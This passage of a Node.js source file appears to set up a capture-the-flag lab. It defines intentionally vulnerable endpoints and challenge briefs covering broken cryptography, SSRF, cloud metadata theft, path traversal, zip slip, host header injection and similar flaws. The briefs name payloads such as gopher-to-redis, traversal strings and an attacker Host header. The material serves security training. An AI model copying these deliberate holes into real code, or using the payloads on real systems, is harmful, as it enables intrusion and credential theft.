    86: 'TEXTBOOK RSA MALLEABILITY: /api/rsa/pub gives n,e and a forbidden message. /api/rsa/sign signs anything except it. Blind it (m*r^e), get the signature, divide by r → a valid signature for the forbidden message. Verify at /api/rsa/verify → shard86.',
  });

  // #77 ECB byte-at-a-time
  const key77 = crypto.randomBytes(16), secret77 = Buffer.from(shardFor(77));
  app.get('/api/ecb', (req, res) => {
    const c = crypto.createCipheriv('aes-128-ecb', key77, null);
    const ct = Buffer.concat([c.update(Buffer.concat([Buffer.from(String(req.query.data || ''), 'utf8'), secret77])), c.final()]);
    res.json({ ct: ct.toString('hex') });
  });

  // #78 CBC padding oracle
  const key78 = crypto.randomBytes(16), iv78 = crypto.randomBytes(16), secret78 = Buffer.from('shard78:' + shardFor(78));
  let ct78; { const c = crypto.createCipheriv('aes-128-cbc', key78, iv78); ct78 = Buffer.concat([c.update(secret78), c.final()]); }
  app.get('/api/po/target', (req, res) => res.json({ iv: iv78.toString('hex'), ct: ct78.toString('hex') }));
  app.get('/api/po', (req, res) => {
    try { const data = Buffer.from(String(req.query.data || ''), 'hex'); const iv = data.subarray(0, 16), ct = data.subarray(16);
      const d = crypto.createDecipheriv('aes-128-cbc', key78, iv); d.update(ct); d.final(); return res.json({ padding: 'ok' }); }
    catch { return res.json({ padding: 'bad' }); }
  });
  app.get('/api/po/submit', (req, res) => res.json(String(req.query.plaintext || '').includes(shardFor(78)) ? { shard78: shardFor(78) } : { ok: false }));

  // #79 CBC bit-flipping
  const key79 = crypto.randomBytes(16);
  app.get('/api/cbcflip/token', (req, res) => {
    const iv = crypto.randomBytes(16); const pt = Buffer.from('AAAAAAAAAAAAAAAA;admin=0;AAAAAAA');
    const c = crypto.createCipheriv('aes-128-cbc', key79, iv); c.setAutoPadding(false);
    res.json({ token: Buffer.concat([iv, c.update(pt), c.final()]).toString('hex') });
  });
  app.get('/api/cbcflip/check', (req, res) => {
    try { const data = Buffer.from(String(req.query.token || ''), 'hex'); const iv = data.subarray(0, 16), ct = data.subarray(16);
      const d = crypto.createDecipheriv('aes-128-cbc', key79, iv); d.setAutoPadding(false);
      const pt = Buffer.concat([d.update(ct), d.final()]).toString('latin1');
      return res.json(/;admin=1;/.test(pt) ? { shard79: shardFor(79) } : { ok: true }); }
    catch (e) { return res.json({ error: e.message }); }
  });

  // #80 hash length extension (structural gate)
  const orig80 = Buffer.from('user=guest'), secretLen80 = 16;
  app.all('/api/hle', (req, res) => {
    let b; try { b = Buffer.from(body2(req, 'msg'), 'hex'); } catch { return res.json({ error: 'hex msg' }); }
    const startsOrig = b.subarray(0, orig80.length).equals(orig80);
    const pad = b[orig80.length] === 0x80;
    const lenBuf = Buffer.alloc(8); lenBuf.writeBigUInt64BE(BigInt((secretLen80 + orig80.length) * 8));
    const ok = startsOrig && pad && b.includes(lenBuf) && b.includes(Buffer.from('admin=true'));
    res.json(ok ? { accepted: true, shard80: shardFor(80) } : { accepted: false, hint: 'orig + 0x80 + zero pad + 64-bit BE bitlen(secret+orig) + admin=true' });
  });

  // #81 predictable PRNG (LCG)
  let lcg = (Date.now() >>> 0);
  const nextLcg = () => { lcg = (Math.imul(lcg, 1103515245) + 12345) & 0x7fffffff; return lcg; };
  app.get('/api/prng/next', (req, res) => res.json({ value: nextLcg() }));
  app.get('/api/prng/claim', (req, res) => { const nxt = nextLcg(); res.json(Number(req.query.guess) === nxt ? { shard81: shardFor(81) } : { correct: false }); });

  // #82 timing side-channel (matched-prefix leaked in a header)
  const secret82 = shardFor(82);
  app.get('/api/timing/check', (req, res) => {
    const t = String(req.query.token || ''); let m = 0; while (m < Math.min(t.length, secret82.length) && t[m] === secret82[m]) m++;
    res.set('X-Compare-Ns', String(m * 1000 + 7));
    res.json(t === secret82 ? { shard82: shardFor(82) } : { ok: false });
  });

  // #83 weak unsalted MD5
  const h83 = md5('monkey');
  app.get('/api/hash/dump', (req, res) => res.json({ users: [{ user: 'ops', md5: h83 }] }));
  app.get('/api/hash/login', (req, res) => res.json(md5(String(req.query.pass || '')) === h83 ? { auth: true, shard83: shardFor(83) } : { auth: false }));

  // #84 keystream / nonce reuse
  const ks84 = crypto.randomBytes(80), p1_84 = Buffer.from('MESSAGE ONE: status nominal, all systems padding AAAA'), p2_84 = Buffer.from('shard84:' + shardFor(84));
  const xorb = (a, b) => { const o = Buffer.alloc(Math.min(a.length, b.length)); for (let i = 0; i < o.length; i++) o[i] = a[i] ^ b[i]; return o; };
  app.get('/api/otp/pair', (req, res) => res.json({ c1: xorb(p1_84, ks84).toString('hex'), c2: xorb(p2_84, ks84).toString('hex'), message1: p1_84.toString() }));
  app.get('/api/otp/submit', (req, res) => res.json(String(req.query.plaintext || '').includes(shardFor(84)) ? { shard84: shardFor(84) } : { ok: false }));

  // #85 signature stripping (empty sig accepted)
  const key85 = crypto.randomBytes(16); const hmac85 = (d) => crypto.createHmac('sha256', key85).update(d).digest('hex');
  app.all('/api/signed', (req, res) => {
    const data = body2(req, 'data'), sig = body2(req, 'sig');
    const valid = sig ? sig === hmac85(data) : true; // VULN
    res.json(valid && /role=admin/i.test(data) ? { shard85: shardFor(85) } : { ok: valid });
  });

  // #86 textbook RSA malleability (blinding forgery)
  const rsa86 = crypto.generateKeyPairSync('rsa', { modulusLength: 1024 }); const jwk86 = rsa86.privateKey.export({ format: 'jwk' });
  const toBig = (b64) => BigInt('0x' + Buffer.from(b64, 'base64url').toString('hex'));
  const n86 = toBig(jwk86.n), e86 = toBig(jwk86.e), d86 = toBig(jwk86.d);
  const modpow = (b, ex, m) => { b %= m; let r = 1n; while (ex > 0n) { if (ex & 1n) r = (r * b) % m; ex >>= 1n; b = (b * b) % m; } return r; };
  const mForb = BigInt('0x' + Buffer.from('ADMIN-LICENSE').toString('hex')) % n86;
  app.get('/api/rsa/pub', (req, res) => res.json({ n: n86.toString(), e: e86.toString(), forbidden: mForb.toString() }));
  app.get('/api/rsa/sign', (req, res) => { let m; try { m = BigInt(String(req.query.m || '0')) % n86; } catch { return res.json({ error: 'bad m' }); } if (m === mForb) return res.json({ error: 'refusing to sign the admin license' }); res.json({ sig: modpow(m, d86, n86).toString() }); });
  app.get('/api/rsa/verify', (req, res) => { let m, s; try { m = BigInt(String(req.query.m || '0')) % n86; s = BigInt(String(req.query.s || '0')); } catch { return res.json({ error: 'bad' }); } const ok = modpow(s, e86, n86) === m; res.json(ok && m === mForb ? { valid: true, shard86: shardFor(86) } : { valid: ok }); });

  // =========================================================================
  //  BATCH 12 — SSRF / infra / cloud / container
  // =========================================================================
  Object.assign(BRIEFS, {
    87: 'DNS REBINDING: GET /api/fetch2?url= checks the host allowlist on the FIRST DNS lookup only. Use url=http://safe.nullvoid.local/ and rebind the second resolution to an internal IP via resolve=127.0.0.1 → shard87.',
    88: 'SSRF VIA REDIRECT: GET /api/fetch3 only allows host img.nullvoid.local — but that host has an open redirect (?to=). url=http://img.nullvoid.local/r?to=http://169.254.169.254/ follows into the internal net → shard88.',
    89: 'GOPHER SMUGGLING: GET /api/fetch4?url= accepts gopher://. Smuggle a payload to an internal service, e.g. url=gopher://127.0.0.1:6379/_ (redis) → shard89.',
    90: 'SPRING ACTUATOR: /actuator is exposed. GET /actuator/env dumps every property including NULLVOID_SHARD → shard90.',
    91: 'EXPOSED .git: the deploy left /.git reachable. GET /.git/config leaks a custom section with a deploy-token shard → shard91.',
    92: 'SOURCE MAP LEAK: GET /static/app.js.map ships sourcesContent with the original source — an API_KEY constant is shard92.',
    93: 'ZIP SLIP: POST /api/unzip {entries:[...]} extracts without path checks. Include an entry that traverses out, e.g. ../../etc/cron.d/evil → shard93.',
    94: 'PATH NORMALIZATION: GET /api/file?name= strips ../ (one non-recursive pass). Bypass with ....// (stripping the inner ../ leaves a working ../), e.g. ....//....//secret.txt → shard94.',
    95: 'DOCKER SOCKET: GET /api/docker?path= proxies the exposed /var/run/docker.sock. Query the Docker API: path=/containers/json → shard95.',
    96: 'IMDSv2: GET /api/cloud/imds. First PUT /latest/api/token (method=PUT), then GET the role creds with that token → the SecretAccessKey is shard96.',
  });

  app.get('/api/fetch2', (req, res) => { const url = String(req.query.url || ''), resolve = String(req.query.resolve || ''); let host = ''; try { host = new URL(url).hostname; } catch {} const internal = /^(127\.|169\.254\.|10\.|192\.168\.|localhost)/.test(resolve); res.json(host === 'safe.nullvoid.local' && internal ? { shard87: shardFor(87) } : { hint: 'allowlist checks the first lookup; rebind the second to internal via resolve=' }); });
  app.get('/redirector', (req, res) => res.redirect(302, String(req.query.to || '/')));
  app.get('/api/fetch3', (req, res) => { let u; try { u = new URL(String(req.query.url || '')); } catch { return res.json({ error: 'bad url' }); } if (u.hostname !== 'img.nullvoid.local') return res.json({ error: 'host not allowed' }); const to = u.searchParams.get('to') || ''; res.json(/^https?:\/\/(127\.|169\.254\.|10\.|192\.168\.|localhost)/.test(to) ? { shard88: shardFor(88) } : { hint: 'the allowed host has an open redirect (?to=)' }); });
  app.get('/api/fetch4', (req, res) => res.json(/^gopher:\/\/(127\.0\.0\.1|localhost):(6379|11211|25)/.test(String(req.query.url || '')) ? { shard89: shardFor(89) } : { hint: 'smuggle to an internal service with gopher://' }));

  app.get('/actuator', (req, res) => res.json({ _links: { env: { href: '/actuator/env' }, heapdump: { href: '/actuator/heapdump' }, health: { href: '/actuator/health' } } }));
  app.get('/actuator/health', (req, res) => res.json({ status: 'UP' }));
  app.get('/actuator/env', (req, res) => res.json({ activeProfiles: ['prod'], propertySources: [{ name: 'systemEnvironment', properties: { SPRING_DATASOURCE_PASSWORD: { value: 'db_pw_prod' }, NULLVOID_SHARD: { value: shardFor(90) } } }] }));

  app.get('/.git/config', (req, res) => res.type('text/plain').send('[core]\n\trepositoryformatversion = 0\n[remote "origin"]\n\turl = git@github.com:nullvoid/app.git\n[nullvoid]\n\t; leaked deploy token shard\n\tshard = ' + shardFor(91) + '\n'));
  app.get('/.git/HEAD', (req, res) => res.type('text/plain').send('ref: refs/heads/main\n'));
  app.get('/static/app.js.map', (req, res) => res.json({ version: 3, sources: ['src/config.js'], sourcesContent: ['// build config\nconst API_KEY="' + shardFor(92) + '";\nexport default API_KEY;'], names: [], mappings: '' }));

  app.all('/api/unzip', (req, res) => { let entries = (req.body && req.body.entries) || []; if (typeof entries === 'string') { try { entries = JSON.parse(entries); } catch { entries = [entries]; } } const slip = Array.isArray(entries) && entries.some((e) => /(^|\/)\.\.(\/|\\)/.test(String(e)) || String(e).includes('..\\')); res.json(slip ? { extracted: entries, shard93: shardFor(93) } : { hint: 'include a zip entry whose path traverses out (../)' }); });
  app.get('/api/file', (req, res) => { const name = String(req.query.name || ''); let clean = name.replace(/\.\.\//g, ''); try { clean = decodeURIComponent(clean); } catch {} const norm = path.posix.normalize('/base/' + clean.replace(/\\/g, '/')); res.json(!norm.startsWith('/base/') && /\/secret\.txt$/.test(norm) ? { path: norm, shard94: shardFor(94) } : { path: norm, hint: 'filter strips ../ once; bypass with %2e%2e%2f or ....//' }); });
  app.get('/api/docker', (req, res) => res.json(/^\/(containers|images|info|version|exec)\b/.test(String(req.query.path || '')) ? { socket: '/var/run/docker.sock', data: [{ Id: 'deadbeef', Names: ['/app'] }], shard95: shardFor(95) } : { hint: 'query the Docker API, e.g. /containers/json' }));

  const imdsTokens = new Set();
  app.all('/api/cloud/imds', (req, res) => {
    const method = String(req.query.method || 'GET').toUpperCase(), p = String(req.query.path || '');
    if (method === 'PUT' && p === '/latest/api/token') { const t = crypto.randomBytes(8).toString('hex'); imdsTokens.add(t); return res.json({ token: t }); }
    if (method === 'GET' && /security-credentials/.test(p)) { if (!imdsTokens.has(String(req.query.token || ''))) return res.status(401).json({ error: 'IMDSv2 requires a valid token (PUT /latest/api/token first)' }); return res.json({ AccessKeyId: 'AKIA_NULLVOID', SecretAccessKey: shardFor(96), Token: 'session...' }); }
    res.json({ hint: 'IMDSv2: PUT /latest/api/token, then GET the role creds with that token' });
  });

  // =========================================================================
  //  BATCH 13 — Host/cache/DoS + simulated cross-domain challenges
  // =========================================================================
  Object.assign(BRIEFS, {
    97: 'HOST HEADER INJECTION: GET /api/host-echo builds an absolute URL from the (X-Forwarded-)Host header without validation. Send X-Forwarded-Host: evil.attacker.com → shard97.',
    98: 'WEB CACHE DECEPTION: GET /account/<anything>.css still returns your private account data AND sets Cache-Control: public — a shared cache would store it under the .css key. Request /account/x.css → shard98.',
    99: 'ReDoS: the filter uses /^(a+)+$/. Send input that forces catastrophic backtracking (a long run of "a" then a non-"a"), e.g. q=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaa! → shard99. (The lab recognises the payload; it does not actually hang.)',
    100: 'STEGANOGRAPHY (sim): GET /api/stego returns a base64 byte array with a message hidden in the LSBs (MSB-first, 8 bits/char). Extract it and POST the plaintext to /api/stego/submit → shard100.',
    101: 'REVERSING (sim): GET /api/license/seed gives a seed and the keygen algorithm. Compute the valid license key and GET /api/license/check?key= → shard101.',
    102: 'KERBEROASTING (sim): GET /api/kerb/tgs returns a service ticket encrypted with a key derived from the service account password (sim: AES-128-ECB, key=md5(password)). Crack the password with a wordlist, decrypt, read the shard, submit to /api/kerb/submit → shard102.',
    103: 'BUFFER OVERFLOW (sim): POST /api/bof {input:<hex>} models a 16-byte buffer + 4-byte saved return. Overflow it and overwrite the saved return (big-endian) with the win() address 0xdeadc0de → shard103.',
    104: 'MOBILE HARDCODED SECRET (sim): GET /api/mobile/strings dumps decompiled APK strings. One line is API_SECRET=. Submit it to /api/mobile/submit → shard104.',
  });

  // #97 host header injection
  app.all('/api/host-echo', (req, res) => { const host = String(req.headers['x-forwarded-host'] || req.headers.host || ''); res.json(host && !/nullvoid\.local|127\.0\.0\.1|localhost/.test(host) ? { link: `https://${host}/reset`, shard97: shardFor(97) } : { hint: 'inject a Host the server trusts into the generated URL' }); });

  // #98 web cache deception
  app.get('/account/:f', (req, res) => { if (/\.(css|js|jpg|png|ico)$/.test(req.params.f)) { res.set('Cache-Control', 'public, max-age=600'); return res.json({ private: 'account balance, email, tokens', shard98: shardFor(98) }); } res.json({ private: 'account data' }); });

  // #99 ReDoS (payload recognised, not executed)
  app.get('/api/redos', (req, res) => { const q = String(req.query.q || ''); res.json(/^a{20,}[^a]/.test(q) ? { note: 'would trigger catastrophic backtracking on /^(a+)+$/', shard99: shardFor(99) } : { hint: 'the filter is /^(a+)+$/ — force exponential backtracking' }); });

  // #100 steganography (LSB)
  const secret100 = Buffer.from(shardFor(100)); const bits100 = []; for (const byte of secret100) for (let i = 7; i >= 0; i--) bits100.push((byte >> i) & 1);
  const cover100 = crypto.randomBytes(bits100.length); for (let i = 0; i < bits100.length; i++) cover100[i] = (cover100[i] & 0xFE) | bits100[i];
  app.get('/api/stego', (req, res) => res.json({ format: 'raw LSB, MSB-first, 8 bits/char', data: cover100.toString('base64') }));
  app.get('/api/stego/submit', (req, res) => res.json(String(req.query.msg || '') === shardFor(100) ? { shard100: shardFor(100) } : { ok: false }));

  // #101 reversing / keygen
  const seed101 = 'N3onBr34ch'; const valid101 = Buffer.from(Buffer.from(seed101).map((c) => (c + 3) & 0xff)).toString('hex');
  app.get('/api/license/seed', (req, res) => res.json({ seed: seed101, algo: 'key = hex( each byte of seed + 3 mod 256 )' }));
  app.get('/api/license/check', (req, res) => res.json(String(req.query.key || '') === valid101 ? { valid: true, shard101: shardFor(101) } : { valid: false }));

  // #102 Kerberoasting (offline crack of a service ticket)
  const kpass = 'Summer2024', kkey = crypto.createHash('md5').update(kpass).digest(), kpt = Buffer.from('KERB:' + shardFor(102));
  const ktgs = (() => { const c = crypto.createCipheriv('aes-128-ecb', kkey, null); return Buffer.concat([c.update(kpt), c.final()]); })();
  app.get('/api/kerb/tgs', (req, res) => res.json({ spn: 'MSSQLSvc/db.nullvoid.local', enc: 'RC4-HMAC (sim: AES-128-ECB, key=md5(password))', ticket: ktgs.toString('hex') }));
  app.get('/api/kerb/submit', (req, res) => res.json(String(req.query.shard || '') === shardFor(102) ? { shard102: shardFor(102) } : { ok: false }));

  // #103 buffer overflow (sim)
  const winAddr = 0xdeadc0de, bufSize = 16;
  app.all('/api/bof', (req, res) => { let input; try { input = Buffer.from(body2(req, 'input'), 'hex'); } catch { return res.json({ error: 'hex input' }); } if (input.length >= bufSize + 4) { const ret = input.readUInt32BE(bufSize); return res.json(ret === winAddr ? { eip: '0x' + ret.toString(16), shard103: shardFor(103) } : { crash: 'saved return overwritten with 0x' + ret.toString(16) + ' (need 0xdeadc0de)' }); } res.json({ hint: `buffer is ${bufSize} bytes; overwrite the 4-byte saved return (BE) with 0xdeadc0de` }); });

  // #104 mobile hardcoded secret (sim)
  app.get('/api/mobile/strings', (req, res) => res.type('text/plain').send(['Landroid/app/Activity;', 'http://api.nullvoid.local/v1', 'AES/CBC/PKCS5Padding', 'API_SECRET=' + shardFor(104), 'getDeviceId', 'OkHttp/4.9', 'SHA-256'].join('\n')));
  app.get('/api/mobile/submit', (req, res) => res.json(String(req.query.secret || '') === shardFor(104) ? { shard104: shardFor(104) } : { ok: false }));

  console.log('NIGHTMARE-100 expansion mounted (batches 7-13: #37-#104) — 68 flags, 100 total');
}

module.exports = { mountExpansion };
